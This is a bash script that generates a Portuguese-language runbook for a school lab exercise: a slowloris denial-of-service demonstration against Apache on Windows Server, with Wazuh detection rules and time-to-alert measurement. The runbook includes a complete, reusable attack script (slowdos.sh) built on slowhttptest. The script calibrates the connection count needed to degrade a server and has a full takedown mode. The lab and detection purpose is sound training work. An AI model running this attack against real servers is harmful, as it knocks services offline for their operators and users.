#!/usr/bin/env bash
set -euo pipefail
BASE="${1:-runbook_slowdos}"

cat > "$BASE.html" <<'HTMLEOF'
<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Runbook slowloris</title>
<style>
body{font-family:Calibri,Arial,sans-serif;font-size:11pt;line-height:1.45;color:#111}
h1{font-size:20pt}h2{font-size:15pt;margin-top:18pt;border-bottom:1px solid #ccc;padding-bottom:2pt}
h3{font-size:12pt;margin-top:12pt}
table{border-collapse:collapse;margin:8pt 0;width:100%}
td,th{border:1px solid #999;padding:4pt;font-size:10pt;vertical-align:top}
th{background:#eee;text-align:left}
pre{font-family:Consolas,monospace;font-size:8.5pt;background:#f5f5f5;padding:6pt;white-space:pre-wrap;border:1px solid #ddd}
code{font-family:Consolas,monospace;background:#f0f0f0}
</style></head><body>

<h1>Runbook — Demonstração de DoS slow-HTTP (slowloris)</h1>
<p>Projeto escolar de cibersegurança · Django + Apache + phpMyAdmin em Windows Server · versão 1.0</p>

<h2>1. Escopo e divisão de responsabilidades</h2>
<p>Este documento cobre os dois lados: preparação do alvo (grupo do site) e execução do ataque (operador ofensivo).</p>
<table>
<tr><th>Papel</th><th>Responsabilidade</th></tr>
<tr><td>Grupo do site</td><td>Preparar e instrumentar o alvo, garantir estabilidade do serviço, tunar regras de deteção com janela de 5 s, recolher alertas</td></tr>
<tr><td>Operador ofensivo</td><td>Calibrar, executar as fases de ataque, produzir o <code>groundtruth.csv</code> em UTC com milissegundos e entregá-lo com hash</td></tr>
</table>
<p>O marco de referência (<code>onset</code>) é responsabilidade do operador ofensivo. Sem ele não há como medir MTTA.</p>

<h2>2. Arquitetura do lab</h2>
<pre>[ Kali — atacante ]  --- host-only, sem NAT ---  [ Windows Server — alvo ]
   192.168.20.x                                     192.168.20.13:80
                                                    Apache mpm_winnt
                                                    mod_wsgi -&gt; Django
                                                    phpMyAdmin
                                                    Agente Wazuh</pre>
<ul>
<li>Rede <b>host-only</b>. NAT desligada no adaptador da VM atacante.</li>
<li>Nenhum proxy reverso, CDN ou IIS/ARR à frente do Apache.</li>
<li>Se ambas as VMs estiverem no mesmo hipervisor: 2 vCPU / 2 GB ao Kali e <code>-c</code> ≤ 360.</li>
</ul>

<h2>3. Ordem de execução</h2>
<ol>
<li>Alvo: 4.1 a 4.4 (verificação e instrumentação).</li>
<li>Alvo: 4.5 (regras de deteção) — <b>antes</b> de atacar.</li>
<li>Atacante: 5.1 a 5.3 (preparação).</li>
<li>Atacante: 5.4 (calibração).</li>
<li>Atacante: 5.5, perfil de degradação.</li>
<li>Correlação: secção 6.</li>
<li>Opcional: perfil de queda.</li>
</ol>

<h2>4. Parte A — Alvo</h2>

<h3>4.1 Confirmar o MPM e o teto de concorrência</h3>
<p>Apache em Windows usa <code>mpm_winnt</code>, baseado em threads. O parâmetro que interessa é <code>ThreadsPerChild</code>.</p>
<pre>httpd -V
findstr /I "ThreadsPerChild ThreadLimit" C:\Apache24\conf\extra\httpd-mpm.conf</pre>
<p>Registar o valor. Default 64; se estiver mais alto, o teto sobe. <b>Não alterar durante o exercício.</b></p>

<h3>4.2 Timeout e KeepAlive</h3>
<pre>findstr /I "Timeout KeepAlive MaxKeepAliveRequests" C:\Apache24\conf\httpd.conf</pre>
<p><code>Timeout</code> tem de ser <b>maior</b> que o <code>-i 10</code> do ataque. Default 60 s serve; abaixo de 15 s as conexões morrem.</p>

<h3>4.3 Confirmar porta e ausência de proxy</h3>
<pre>netstat -ano | findstr :80</pre>
<p>O PID na 80 tem de ser o <code>httpd.exe</code>. Outro processo é proxy.</p>

<h3>4.4 Instrumentação de baseline</h3>
<pre>LoadModule status_module modules/mod_status.so
&lt;Location /server-status&gt;
    SetHandler server-status
    Require ip 192.168.20.0/24
&lt;/Location&gt;</pre>
<p>Baseline de 30 s antes de cada execução:</p>
<pre>1..30 | ForEach-Object {
  $n = (Get-NetTCPConnection -LocalPort 80 -State Established -ErrorAction SilentlyContinue).Count
  "$((Get-Date).ToUniversalTime().ToString('o')),$n" | Add-Content C:\lab\baseline.csv
  Start-Sleep 1
}</pre>

<h3>4.5 Deteção no Wazuh com janela de 5 s</h3>
<p>As regras web de fábrica usam <code>timeframe</code> de 300–360 s. Para 5 s é obrigatório criar regras próprias. Três vetores:</p>
<p><b>a) Contagem de conexões</b> — o mais fiável para 5 s. No <code>ossec.conf</code> do agente:</p>
<pre>&lt;localfile&gt;
  &lt;log_format&gt;full_command&lt;/log_format&gt;
  &lt;command&gt;powershell -NoProfile -Command "(Get-NetTCPConnection -LocalPort 80 -State Established).Count"&lt;/command&gt;
  &lt;frequency&gt;5&lt;/frequency&gt;
&lt;/localfile&gt;</pre>
<p><b>b) Flood de 408 no error log</b> — regra custom com <code>frequency="10" timeframe="5"</code>.</p>
<p><b>c) <code>server-status</code></b> — leitura do scoreboard, terceiro sinal.</p>
<p>Confirmar os SIDs reais no ruleset antes de os citar no relatório.</p>

<h3>4.6 O que não fazer durante o teste</h3>
<ul>
<li>Não reiniciar o Apache.</li>
<li>Não correr Windows Update.</li>
<li>Não deixar sessão RDP ativa a consumir CPU.</li>
<li>Não mexer nas regras do Wazuh a meio.</li>
</ul>

<h2>5. Parte B — Atacante (Kali)</h2>

<h3>5.1 Preparação da VM e da rede</h3>
<pre>sudo apt install -y slowhttptest chrony
ip -4 a
ip route get 192.168.20.13</pre>
<p>A rota tem de sair pela interface host-only.</p>

<h3>5.2 Limites e sincronismo</h3>
<pre>ulimit -Hn      # se for 1024, ajustar /etc/security/limits.conf
ulimit -n 8192
sudo systemctl enable --now chrony
chronyc tracking | grep -E 'System time|Leap'</pre>
<p>Desvio acima de 100 ms invalida a medição de janela de 5 s.</p>

<h3>5.3 Script de ataque</h3>
<p>Guardar como <code>slowdos.sh</code> e rever as variáveis no topo.</p>
<pre>#!/usr/bin/env bash
# slowdos.sh — DoS slow-HTTP com ground truth em UTC (ms)
set -euo pipefail

TARGET="${TARGET:-http://192.168.20.13/}"
MODE="${MODE:--H}"
CONNS="${CONNS:-120}"
RATE="${RATE:-20}"
INTERVAL="${INTERVAL:-10}"
DURATION="${DURATION:-120}"
GRACE="${GRACE:-20}"
SAMPLE_INTERVAL="${SAMPLE_INTERVAL:-1}"
PROBE_TIMEOUT="${PROBE_TIMEOUT:-5}"
LAT_THRESHOLD="${LAT_THRESHOLD:-5.0}"
BASELINE_SECS="${BASELINE_SECS:-20}"
RECOVERY_TIMEOUT="${RECOVERY_TIMEOUT:-90}"
FD_MIN="${FD_MIN:-2048}"

STAMP="$(date -u +%Y%m%dT%H%M%SZ)"
OUTDIR="${OUTDIR:-./run_$STAMP}"
CSV="$OUTDIR/groundtruth.csv"
RAW="$OUTDIR/slowhttptest.log"
STATS="$OUTDIR/stats"

HOST=$(printf '%s' "$TARGET" | sed -E 's#^https?://##; s#/.*$##; s#:.*$##')
PORT=$(printf '%s' "$TARGET" | sed -nE 's#^https?://[^:/]+:([0-9]+).*#\1#p')
[ -n "${PORT:-}" ] || { case "$TARGET" in https://*) PORT=443 ;; *) PORT=80 ;; esac; }

ATTACK_PID=""; ONSET_MS=""; RECOVERED=0

cleanup() {
  if [ -n "$ATTACK_PID" ] &amp;&amp; kill -0 "$ATTACK_PID" 2&gt;/dev/null; then
    kill -TERM "$ATTACK_PID" 2&gt;/dev/null || true
    wait "$ATTACK_PID" 2&gt;/dev/null || true
  fi
}
trap cleanup EXIT INT TERM

log_ev() {
  printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s\n' \
    "$1" "$2" "$(date -u +%s%3N)" "$(date -u +%Y-%m-%dT%H:%M:%S.%3NZ)" \
    "$(awk '{printf "%.3f", $1}' /proc/uptime)" \
    "$TARGET" "$SRC_IP" "$CONNS" "$RATE" "$MODE" \
    "${3:-}" "${4:-}" "${5:-}" "${6:-}" &gt;&gt; "$CSV"
}

probe() {
  local out
  out=$(curl -sS -o /dev/null -m "$PROBE_TIMEOUT" -w '%{http_code} %{time_total}' "$TARGET" 2&gt;/dev/null) || out="000 ${PROBE_TIMEOUT}"
  printf '%s' "$out"
}

established() { ss -Htan state established "( sport = :$PORT )" 2&gt;/dev/null | wc -l | tr -d ' '; }

preflight() {
  local missing=0
  for t in slowhttptest curl ss awk sha256sum; do
    command -v "$t" &gt;/dev/null || { echo "falta: $t" &gt;&amp;2; missing=1; }
  done
  [ "$missing" -eq 0 ] || exit 1

  local hard; hard=$(ulimit -Hn)
  if [ "$hard" != "unlimited" ] &amp;&amp; [ "$hard" -lt $((CONNS + 200)) ]; then
    echo "hard limit -n=$hard insuficiente" &gt;&amp;2; exit 1
  fi
  ulimit -n "$FD_MIN" 2&gt;/dev/null || true

  SRC_IP=$(ip -4 route get "$HOST" 2&gt;/dev/null | awk '{for(i=1;i&lt;=NF;i++) if($i=="src"){print $(i+1); exit}}')
  [ -n "${SRC_IP:-}" ] || SRC_IP="desconhecido"

  local r; r=$(probe)
  case "$r" in 000*) echo "alvo inacessivel" &gt;&amp;2; exit 1 ;; esac
  echo "preflight ok | $TARGET porta $PORT src $SRC_IP"
}

init_csv() {
  mkdir -p "$OUTDIR"
  printf '%s\n' "event,phase,epoch_ms_utc,iso8601_utc,mono_offset_s,target,source_ip,connections,rate_per_s,mode,http_code,time_total_s,established_local,note" &gt; "$CSV"
}

write_manifest() {
  {
    echo "# Run $STAMP"
    echo "- alvo: $TARGET porta $PORT"
    echo "- origem: $SRC_IP"
    echo "- modo $MODE | c $CONNS | r $RATE | i $INTERVAL | l $DURATION | grace $GRACE"
    echo "## Offset de clock"
    if command -v chronyc &gt;/dev/null; then chronyc tracking 2&gt;/dev/null | sed 's/^/    /'
    elif command -v ntpdate &gt;/dev/null; then ntpdate -q "$HOST" 2&gt;&amp;1 | sed 's/^/    /'
    else timedatectl 2&gt;/dev/null | sed 's/^/    /'; fi
    echo "## Integridade"
    sha256sum "$CSV" "$RAW" 2&gt;/dev/null || true
  } &gt; "$OUTDIR/README.md"
}

baseline() {
  log_ev baseline_start baseline "" "" "$(established)"
  local end=$(( $(date -u +%s) + BASELINE_SECS ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe); log_ev sample baseline "${r%% *}" "${r##* }" "$(established)"; sleep "$SAMPLE_INTERVAL"
  done
  log_ev baseline_end baseline "" "" "$(established)"
}

sampler() {
  while :; do
    local r code lat est now
    r=$(probe); code=${r%% *}; lat=${r##* }; est=$(established)
    log_ev sample attack "$code" "$lat" "$est"
    if [ -z "$ONSET_MS" ]; then
      local hit=0
      case "$code" in 2??|3??) ;; *) hit=1 ;; esac
      awk -v a="$lat" -v b="$LAT_THRESHOLD" 'BEGIN{exit !(a+0&gt;=b+0)}' &amp;&amp; hit=1
      if [ "$hit" -eq 1 ]; then
        ONSET_MS=$(date -u +%s%3N); log_ev onset attack "$code" "$lat" "$est" "primeira degradacao"
      fi
    fi
    now=$(date -u +%s%3N)
    [ -n "$ONSET_MS" ] &amp;&amp; [ $(( now - ONSET_MS )) -ge $(( GRACE * 1000 )) ] &amp;&amp; return 0
    [ $(( now - ATTACK_T0 )) -ge $(( DURATION * 1000 )) ] &amp;&amp; return 0
    sleep "$SAMPLE_INTERVAL"
  done
}

recovery() {
  local ok=0 end=$(( $(date -u +%s) + RECOVERY_TIMEOUT ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe); log_ev sample recovery "${r%% *}" "${r##* }" "$(established)"
    case "${r%% *}" in 2??) ok=$((ok+1)) ;; *) ok=0 ;; esac
    [ "$ok" -ge 3 ] &amp;&amp; { log_ev recovery_ok recovery "" "" "$(established)"; RECOVERED=1; return 0; }
    sleep "$SAMPLE_INTERVAL"
  done
  log_ev recovery_timeout recovery "" "" "$(established)"
}

run_attack() {
  init_csv; preflight; write_manifest; echo "saida: $OUTDIR"
  baseline
  ATTACK_T0=$(date -u +%s%3N)
  log_ev attack_start attack "" "" "$(established)"
  slowhttptest "$MODE" -c "$CONNS" -r "$RATE" -i "$INTERVAL" -l "$DURATION" \
    -p 2 -t GET -u "$TARGET" -x 24 -v 2 -g -o "$STATS" &gt; "$RAW" 2&gt;&amp;1 &amp;
  ATTACK_PID=$!
  sampler || true
  log_ev attack_end attack "" "" "$(established)"
  kill -TERM "$ATTACK_PID" 2&gt;/dev/null || true; wait "$ATTACK_PID" 2&gt;/dev/null || true; ATTACK_PID=""
  recovery; write_manifest
  echo "onset ${ONSET_MS:-nenhum} | recuperado $RECOVERED | csv $CSV"
}

calibrate() {
  for c in 40 60 90 120 180 240 360; do
    CONNS="$c"; echo "--- c=$c"
    slowhttptest -H -c "$c" -r 20 -i 10 -l 25 -p 1 -t GET -u "$TARGET" -x 24 &gt;/dev/null 2&gt;&amp;1 &amp;
    local pid=$! bad=0
    for _ in $(seq 1 20); do
      sleep 1; local r; r=$(probe)
      case "${r%% *}" in 2??|3??) ;; *) bad=1; break ;; esac
    done
    kill -TERM "$pid" 2&gt;/dev/null || true; wait "$pid" 2&gt;/dev/null || true
    if [ "$bad" -eq 1 ]; then
      echo "=&gt; joelho em -c $c. Degradacao: $c / Queda: $(( c * 3 ))"; return 0
    fi
    sleep 5
  done
  echo "=&gt; sem degradacao ate 360; suspeitar de proxy ou event-driven"
}

case "${1:-run}" in
  run) run_attack ;;
  calibrate) preflight; calibrate ;;
  *) echo "uso: $0 [run|calibrate]" &gt;&amp;2; exit 1 ;;
esac</pre>

<h3>5.4 Calibração</h3>
<pre>chmod +x slowdos.sh
./slowdos.sh calibrate</pre>
<p>Procura o joelho de degradação e devolve o valor recomendado. Nada até 360 = suspeitar de proxy.</p>

<h3>5.5 Execução</h3>
<pre># degradação (usar o valor do calibrate)
TARGET=http://192.168.20.13/ CONNS=120 ./slowdos.sh run

# queda
TARGET=http://192.168.20.13/ CONNS=360 GRACE=10 ./slowdos.sh run</pre>

<h2>6. Parte C — Correlação e métricas</h2>

<h3>6.1 Schema do groundtruth.csv</h3>
<table>
<tr><th>Coluna</th><th>Conteúdo</th></tr>
<tr><td><code>event</code></td><td>baseline_start, baseline_end, attack_start, sample, onset, attack_end, recovery_ok, recovery_timeout</td></tr>
<tr><td><code>phase</code></td><td>baseline, attack, recovery</td></tr>
<tr><td><code>epoch_ms_utc</code></td><td>epoch em milissegundos, UTC</td></tr>
<tr><td><code>iso8601_utc</code></td><td>ISO-8601 com milissegundos e Z</td></tr>
<tr><td><code>http_code</code>, <code>time_total_s</code></td><td>resultado da sonda</td></tr>
<tr><td><code>established_local</code></td><td>conexões estabelecidas vistas pelo atacante</td></tr>
</table>
<p>Só <code>onset</code> serve como <code>t0</code>.</p>

<h3>6.2 Cálculo</h3>
<pre>MTTA = t_alerta - t_onset</pre>
<ul>
<li>Alerta antes do <code>onset</code> → deteção proativa.</li>
<li>Alerta na fase attack após <code>onset</code> → verdadeiro positivo.</li>
<li>Alerta após <code>recovery_ok</code> → falso positivo tardio.</li>
<li>Fase attack sem alerta → falso negativo.</li>
</ul>

<h3>6.3 Integridade</h3>
<p>Entregar CSV, log e hashes. O recetor confirma com <code>sha256sum -c</code>.</p>

<h2>7. Cronograma sugerido</h2>
<table>
<tr><th>Fase</th><th>Duração</th></tr>
<tr><td>Preparação do alvo e regras</td><td>30 min</td></tr>
<tr><td>Baseline e calibração</td><td>15 min</td></tr>
<tr><td>Perfil de degradação</td><td>3 min + recovery</td></tr>
<tr><td>Análise conjunta</td><td>20 min</td></tr>
<tr><td>Perfil de queda (opcional)</td><td>3 min + recovery</td></tr>
</table>

<h2>8. Armadilhas e troubleshooting</h2>
<table>
<tr><th>Sintoma</th><th>Causa</th><th>Correção</th></tr>
<tr><td>Relatório mostra serviço sempre disponível</td><td><code>-p</code> alto (intervalo de sonda, não porta)</td><td><code>-p 1</code> ou <code>-p 2</code></td></tr>
<tr><td>Ataque não degrada nada</td><td><code>-c</code> abaixo do teto real</td><td>correr <code>calibrate</code></td></tr>
<tr><td>Host do hipervisor congela</td><td>RAM insuficiente, <code>-c</code> exagerado</td><td>2 GB para o Kali, <code>-c</code> ≤ 360</td></tr>
<tr><td>Erros de socket no atacante</td><td><code>ulimit -n</code> baixo</td><td><code>ulimit -n 8192</code></td></tr>
<tr><td>Conexões morrem sozinhas</td><td><code>Timeout</code> do Apache menor que <code>-i</code></td><td><code>-i 10</code>, <code>Timeout</code> ≥ 30</td></tr>
<tr><td>Nada acontece com <code>-c</code> alto</td><td>IIS/ARR à frente</td><td>apontar à porta de origem</td></tr>
<tr><td>MTTA absurdo</td><td>relógios dessincronizados</td><td><code>chronyc tracking</code></td></tr>
</table>

<h2>9. Anexo — parâmetros do ataque</h2>
<table>
<tr><th>Flag</th><th>Significado</th><th>Valor</th></tr>
<tr><td><code>-H</code></td><td>slow headers (slowloris)</td><td>principal para mpm_winnt</td></tr>
<tr><td><code>-B</code></td><td>slow body (R-U-Dead-Yet)</td><td>alternativa</td></tr>
<tr><td><code>-X</code></td><td>slow read</td><td>alternativa</td></tr>
<tr><td><code>-c</code></td><td>conexões</td><td>do <code>calibrate</code></td></tr>
<tr><td><code>-r</code></td><td>conexões por segundo</td><td>20</td></tr>
<tr><td><code>-i</code></td><td>intervalo de follow-up</td><td>10 s</td></tr>
<tr><td><code>-l</code></td><td>duração</td><td>120 s</td></tr>
<tr><td><code>-p</code></td><td>intervalo de sonda</td><td>2 s</td></tr>
<tr><td><code>-x</code></td><td>máx. de follow-up em bytes</td><td>24</td></tr>
</table>

</body></html>
HTMLEOF

if command -v pandoc >/dev/null 2>&1; then
  pandoc "$BASE.html" -o "$BASE.docx"
  echo "gerado: $BASE.docx"
else
  cp "$BASE.html" "$BASE.doc"
  echo "gerado: $BASE.doc — abre no Word e faz Guardar como .docx"
fi
